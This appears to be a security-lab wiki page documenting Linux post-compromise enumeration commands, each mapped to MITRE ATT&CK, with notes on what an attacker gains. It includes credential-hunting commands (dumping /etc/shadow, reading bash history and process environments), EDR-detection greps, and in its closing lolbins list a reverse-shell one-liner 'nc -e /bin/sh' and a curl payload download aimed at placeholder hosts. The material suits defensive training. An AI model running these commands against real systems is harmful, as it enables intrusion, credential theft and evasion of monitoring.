- [[Home]]
# Task 1: Enumeration
## Baseline Commands

### 1. Current user, groups, and privileges
Command: `id` <br>
<img width="538" height="36" alt="{94FC811F-2FE1-416B-949C-7CDA56909B8F}" src="https://github.com/user-attachments/assets/63b81ac4-bebf-429f-89bf-d1c664737a74" />
<br>
What it does: Prints the current UID/GID and all group memberships. <br>
Reveals: Group memberships (sudo, docker, adm) that point to privilege-escalation paths; UID 0 = already root. <br>
MITRE: T1033, T1087.001 <br>

### 2. Running processes

Command: `ps aux` <br>
<img width="823" height="467" alt="{1698B8F5-2628-4AF4-B39E-0ED7CCBA722A}" src="https://github.com/user-attachments/assets/866c91b2-a01a-44a5-b328-9a51b3f62fe7" />
<br>
What it does: Lists every running process with user, PID, and full command line. <br>
Reveals: Services to target, credentials passed on command lines, and which security agents are running. <br>
MITRE: T1057 <br>

### 3. Open network sockets and connections

Command: `ss -tulpn`<br>
<img width="802" height="483" alt="{24DBFB3F-5B3B-4E0D-AE2F-3B02B8A60C56}" src="https://github.com/user-attachments/assets/d1019a44-7529-4f1b-b82e-645ac11151af" />
<br>
What it does: Shows listening TCP/UDP sockets plus the owning process/PID. <br>
Reveals: Exposed services and ports, and active connections for lateral-movement targeting. <br>
MITRE: T1049 <br>

### 4. Running services

Command: `systemctl list-units --type=service --state=running`<br>
<img width="820" height="434" alt="{99C50CF9-C256-479E-9315-7BC17B10AD8F}" src="https://github.com/user-attachments/assets/13b3bc3f-961d-49bb-ac16-fefb4e99bcd1" />
<br>
What it does: Lists active systemd services. <br>
Reveals: What the host does (web, db, SMB) and which services could be abused for persistence. <br>
MITRE: T1007 <br>

### 5. All local user accounts
Command: `cat /etc/passwd` <br>
<img width="724" height="490" alt="{FA7B1CFB-6A53-432D-A6D7-8E10E657ED37}" src="https://github.com/user-attachments/assets/9b6f6f42-d903-4e94-a3bf-3cb762e5cf54" />
<br>
What it does: Dumps every local account, its UID, home dir, and login shell. <br>
Reveals: Valid usernames for targeting, service accounts, and who has a real shell. <br>
MITRE: T1087.001 <br>

### 6. All local groups
Command: `cat /etc/group`<br>
<img width="357" height="579" alt="{9AACB4BD-E56B-4D4A-86F8-49F389B9B137}" src="https://github.com/user-attachments/assets/7a582004-84d3-40c8-8162-cbb17a8fbfde" />
What it does: Lists all local groups and their members. <br>
Reveals: High-value group memberships (sudo, docker, adm) that grant elevated access(in this screenshot: syslog, ubuntu, tcarpenter, rnovelli, nkatz). <br>
MITRE: T1069.001 <br>

### 7. Users in the sudo (administrators) group
Command: `getent group sudo`<br>
<img width="351" height="37" alt="{E41ED628-49A1-43C0-BB04-635E557C0DA0}" src="https://github.com/user-attachments/assets/ff846948-b1d4-449b-971f-f0fcef680e4f" />
<br>
What it does: Shows the members of the admin group. <br>
Reveals: Exactly which accounts can escalate to root, accounts worth compromising. <br>
MITRE: T1069.001 <br>

### 8. Network configuration (IP, gateway, DNS)
Command: `ip addr; ip route; cat /etc/resolv.conf` <br>
<img width="817" height="652" alt="{748875A8-5F91-4BA4-99BE-945D922D6BB9}" src="https://github.com/user-attachments/assets/c7a8fd42-d5f5-47f2-96db-e31aeb1911ab" />
<br>
What it does: Shows interfaces/IPs, routing table, and DNS servers. <br>
Reveals: Internal subnets and gateways to pivot into, plus internal DNS infrastructure. <br>
MITRE: T1016 <br>

### 9. Firewall policies
Command: `sudo iptables -L -n -v` <br>
<img width="836" height="57" alt="{E5B791FF-ECCF-4737-BFFB-111B9B9D72E9}" src="https://github.com/user-attachments/assets/acead1eb-808d-4fc2-a53b-e4402e1bad0b" /><br>
What it does: Prints firewall rule chains and counters. <br>
Reveals: Which ports/egress paths are allowed. Useful for choosing C2 and exfil channels. Requires root so could not execute.<br>
MITRE: T1016 <br>

### 10. ARP table
Command: `ip neigh`<br>
<img width="463" height="36" alt="{0D63854E-857A-4ADF-ACD1-A2D4ED9E76BE}" src="https://github.com/user-attachments/assets/8e3a6f73-c935-4a54-a648-4d7857ec35db" /><br>
What it does: Lists recently contacted neighbors (IP↔MAC). <br>
Reveals: Other live hosts on the segment for lateral movement. <br>
MITRE: T1016, T1018 <br>

### 11. SMB sessions
Command: `sudo smbstatus`<br>
<img width="465" height="68" alt="{3D65A954-9B9F-4034-9272-0EB5E40CA76E}" src="https://github.com/user-attachments/assets/70a3c060-20b4-41bf-9e48-0e41f13513d2" />
<br>
What it does: Shows active Samba sessions, connections, and locked files. Samba is not installed so doesn't show anything. <br>
Reveals: Connected users and shared resources; absence/error documents SMB isn't present.<br>
MITRE: T1049<br>

### 12. System information
Command: `uname -a; hostnamectl`<br>
<img width="827" height="195" alt="{BC964C0E-58AC-40B2-9D0B-4DF672A0B43D}" src="https://github.com/user-attachments/assets/bce9b62f-2a43-4f97-88ee-d261ffd63f12" />
<br>
What it does: Prints kernel, architecture, OS, and machine identity. <br>
Reveals: OS/kernel version to match against known exploits; hostname for context. <br>
MITRE: T1082  <br>

## Commands to Discover
### 13. Sudo privileges incl NOPASSWD
Command: `sudo -l`<br>

What it does: Lists what the current user may run via sudo.<br>
Reveals: NOPASSWD entries or exploitable binaries = direct privilege escalation.<br>
MITRE: T1069.001, T1548.003<br>

### 14. Logged-in users, sessions, login history
Command: `who; w; last; lastlog`<br>

What it does: Shows current sessions and historical logins. <br>
Reveals: Admin activity patterns and source IPs; when to stay quiet to avoid detection. <br>
MITRE: T1033
 
### 15. Shell command history
Command: `cat ~/.bash_history` <br>

What it does: Reads saved shell history. <br>
Reveals: Credentials, hostnames, and commands typed by users — frequent source of plaintext secrets. <br>
MITRE: T1552.003 

### 16. Environment variables
Command: `env` (process: `sudo tr '\0' '\n' < /proc/1/environ`)<br>

What it does: Dumps environment variables of the shell/process. <br>
Reveals: API keys, tokens, and DB strings commonly stored in env vars. <br>
MITRE: T1082, T1552

### 17. SUID and SGID binaries
Command: `find / -perm -4000 -type f 2>/dev/null; find / -perm -2000 -type f 2>/dev/null`<br>

What it does: Finds binaries that run with owner/group privileges. <br>
Reveals: Non-standard SUID binaries (GTFOBins) = local privilege escalation. <br>
MITRE: T1083, T1548.001

### 18. File capabilities
Command: `getcap -r / 2>/dev/null`<br>

What it does: Lists binaries with Linux capabilities set. <br>
Reveals: cap_setuid/cap_dac_override etc. = escalation without full SUID. <br>
MITRE: T1083

### 19. Scheduled tasks: cron + systemd timers
Command: `crontab -l; cat /etc/crontab; ls -la /etc/cron.*; systemctl list-timers --all`<br>

What it does: Enumerates scheduled jobs and timers. <br>
Reveals: Writable scripts run by root = escalation/persistence opportunities. <br>
MITRE: T1053.003, T1053.006

### 20. Installed security tools / EDR agents
Command: `ps aux | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd'; systemctl list-units --type=service | grep -iE 'falcon|crowd|clamav|wazuh|osquery|auditd'`<br>

What it does: Looks for running defensive agents. <br>
Reveals: What monitoring is present so the attacker can evade or disable it. <br>
MITRE: T1518.001

### 21. Installed software package inventory
Command: `dpkg -l` (RHEL: `rpm -qa`)<br>

What it does: Lists installed packages and versions. <br>
Reveals: Vulnerable/outdated software to exploit. <br>
MITRE: T1518

### 22. Kernel version and build
Command: `uname -a; cat /proc/version`<br>

What it does: Prints kernel version and build/compiler info. <br>
Reveals: Exact kernel for matching public privilege-escalation exploits. <br>
MITRE: T1082

### 23. Mounted filesystems and free disk space
Command: `mount; df -h; cat /etc/fstab`<br>

What it does: Shows mounts, usage, and boot-time mount config. <br>
Reveals: Network mounts, credentials in fstab, and space for staging stolen data. <br>
MITRE: T1082

### 24. SSH keys, authorized_keys, and config
Command: `ls -la ~/.ssh; cat ~/.ssh/authorized_keys; cat /etc/ssh/sshd_config`<br>

What it does: Enumerates SSH keys and server config. <br>
Reveals: Private keys for lateral movement and persistence via authorized_keys. <br>
MITRE: T1552.004

### 25. Password hash store — permissions and readability
Command: `ls -l /etc/shadow; sudo cat /etc/shadow`<br>

What it does: Checks shadow file perms and dumps hashes (root). <br>
Reveals: Readable shadow = offline hash cracking of every account. <br>
MITRE: T1003.008

### 26. Authentication events / failed logins
Command: `sudo grep -iE 'fail|invalid' /var/log/auth.log` (RHEL: `/var/log/secure`)<br>

What it does: Pulls auth successes/failures from logs. <br>
Reveals: Valid usernames, brute-force sources, and admin login patterns. <br>
MITRE: T1087.001

### 27. Running containers / docker socket permissions
Command: `docker ps; ls -l /var/run/docker.sock`<br>

What it does: Lists containers and checks runtime socket perms. <br>
Reveals: Writable docker.sock = trivial root/host escape. <br>
MITRE: T1613, T1611

### 28. SELinux or AppArmor status
Command: `sestatus; getenforce; sudo aa-status`<br>

What it does: Reports mandatory-access-control state. <br>
Reveals: Permissive/disabled MAC removes a key barrier to exploitation. <br>
MITRE: T1518.001

### 29. Exported NFS / network file shares
Command: `cat /etc/exports; sudo exportfs -v; showmount -e localhost`<br>

What it does: Lists NFS exports and their options. <br>
Reveals: no_root_squash exports = remote root file writes/escalation. <br>
MITRE: T1135

### 30. Hostname, FQDN, and domain membership
Command: `hostname -f; hostnamectl; cat /etc/hosts; realm list`<br>

What it does: Shows machine identity and any domain join. <br>
Reveals: AD/LDAP domain membership opens enterprise-wide attack paths. <br>
MITRE: T1016, T1082

### 31. World-writable files and directories
Command: `find / -xdev -type d -perm -0002 2>/dev/null; find / -xdev -type f -perm -0002 2>/dev/null`<br>

What it does: Finds world-writable paths in system locations. <br>
Reveals: Writable scripts/configs run by privileged processes = escalation/persistence. <br>
MITRE: T1083

### 32. Files opened by processes (incl deleted-but-open)
Command: `sudo lsof -nP; sudo lsof +L1`<br>

What it does: Lists open file handles, including unlinked files. <br>
Reveals: Open logs/sockets and deleted-but-running malware or secrets still held in memory. <br>
MITRE: T1083

## Additional lolbins
### 1. curl 
**Command**: `curl -s -o /tmp/f http://host/f`
**Gathers**: Pulls files from / pushes files to remote hosts.
**Why an attacker wants it**: Download tooling and exfiltrate data using a trusted, preinstalled binary (no custom uploads).
**MITRE**: T1105, T1048

### 2. nc
* **Command**: `nc -zv target 1-1024, nc -e /bin/sh host port`
* **Gathers**: Port state on remote hosts; raw TCP/UDP channels.
* **Why an attacker wants it**: Internal port scanning, banner grabbing, and reverse shells / C2 without extra software.
* **MITRE**: T1046, T1095

### 3. awk
* **Command**: `awk 'BEGIN{system("id")}' , awk '{print}' /etc/passwd`
* **Gathers**: Reads arbitrary files and executes commands.
* **Why an attacker wants it**: File read and command execution in restricted shells (classic GTFOBins bypass).
* **MITRE**: T1059.004, T1083

### 4. getent
* **Command**: `getent passwd` , `getent group` , `getent hosts`
* **Gathers**: User/group/host data from all NSS backends, including LDAP/AD.
* **Why an attacker wants it**: Enumerates directory accounts/hosts beyond local files when the box is domain-joined.
* **MITRE**: T1087, T1069

### 5. dig
* **Command**: `dig any domain.local` , `dig axfr domain.local @dns` , `host -l domain.local`
* **Gathers**: DNS records and (if misconfigured) full zone transfers.
* **Why an attacker wants it**: Maps internal hosts and services from DNS for targeting and lateral movement.
* **MITRE**: T1016, T1018, T1590